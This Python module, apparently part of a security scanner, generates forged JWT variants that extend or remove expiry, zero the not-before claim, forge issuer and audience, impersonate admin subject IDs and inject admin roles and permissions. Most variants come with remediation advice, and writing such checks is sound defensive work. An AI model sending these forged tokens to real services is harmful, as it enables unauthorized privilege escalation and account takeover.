"""JWT claim tampering: exp/nbf/iss/aud/sub/role forgery.

These attacks assume signature verification is intact (or bypassed by
one of the header attacks). They flip the claim contents to escalate
privileges or extend token lifetime.
"""
from __future__ import annotations

from typing import Any

from commonkit.jwt_util import JWT, encode_jwt
from wraith.mutations import TokenVariant


def build(jwt: JWT) -> list[TokenVariant]:
    variants = []
    base_payload = dict(jwt.payload)

    # exp bump
    p = dict(base_payload)
    p["exp"] = 9999999999
    variants.append(TokenVariant(
        module="jwt_claims", name="exp_bump",
        description="Extend the exp claim to year 2286. Chained with a sig attack, this grants perpetual access.",
        token=encode_jwt(dict(jwt.header), p, signature=b""),
        severity_hint="HIGH",
        remediation="Server-side exp validation is mandatory; do not accept tokens with future-dated exp beyond a reasonable maximum.",
    ))

    # exp removed
    p = {k: v for k, v in base_payload.items() if k != "exp"}
    variants.append(TokenVariant(
        module="jwt_claims", name="exp_removed",
        description="Remove exp claim entirely. Broken validators default to accepting non-expiring tokens.",
        token=encode_jwt(dict(jwt.header), p, signature=b""),
        severity_hint="HIGH",
        remediation="Reject tokens with missing exp; treat absent exp as expired.",
    ))

    # nbf=0 (bypass not-before)
    p = dict(base_payload)
    p["nbf"] = 0
    variants.append(TokenVariant(
        module="jwt_claims", name="nbf_zero",
        description="Set nbf=0 to bypass 'not-before' checks that reject early-use tokens.",
        token=encode_jwt(dict(jwt.header), p, signature=b""),
        severity_hint="MEDIUM",
    ))

    # iss forgery
    p = dict(base_payload)
    p["iss"] = "attacker-issuer"
    variants.append(TokenVariant(
        module="jwt_claims", name="iss_forge",
        description="Change iss to a value not in the trusted issuer list; servers that don't validate iss accept it.",
        token=encode_jwt(dict(jwt.header), p, signature=b""),
        severity_hint="HIGH",
        remediation="Validate iss against a whitelist; reject unknown issuers.",
    ))

    # aud confusion
    p = dict(base_payload)
    p["aud"] = ["admin-api", "internal-svc", p.get("aud", "user-api")]
    variants.append(TokenVariant(
        module="jwt_claims", name="aud_confusion",
        description="Add extra audiences including admin/internal targets. Servers checking membership-not-equality accept it.",
        token=encode_jwt(dict(jwt.header), p, signature=b""),
        severity_hint="HIGH",
        remediation="Validate aud with strict equality against the service's expected audience.",
    ))

    # sub forgery to well-known admin IDs
    for target_sub in ("1", "0", "admin", "administrator", "root"):
        p = dict(base_payload)
        p["sub"] = target_sub
        p["user_id"] = target_sub
        p["userId"] = target_sub
        p["uid"] = target_sub
        variants.append(TokenVariant(
            module="jwt_claims", name=f"sub_forge_{target_sub}",
            description=f"Forge sub/user_id to '{target_sub}' — common admin identifiers.",
            token=encode_jwt(dict(jwt.header), p, signature=b""),
            severity_hint="HIGH",
            remediation="Verify sub against the authoritative user record; never trust the token's stated identity alone for authorization.",
        ))

    # role/permission injection
    p = dict(base_payload)
    p["role"] = "admin"
    p["roles"] = ["admin", "superuser", "root"]
    p["scope"] = "admin openid profile email offline_access"
    p["permissions"] = ["*", "admin:*", "user:read", "user:write"]
    p["isAdmin"] = True
    p["admin"] = True
    p["is_staff"] = True
    p["is_superuser"] = True
    variants.append(TokenVariant(
        module="jwt_claims", name="role_injection",
        description="Inject every common role/permission claim variant with admin values. Servers that trust the token's claims for authorization escalate.",
        token=encode_jwt(dict(jwt.header), p, signature=b""),
        severity_hint="CRITICAL",
        remediation="Authorize from the server-side identity/role store, not from the token's self-declared claims.",
    ))

    return variants
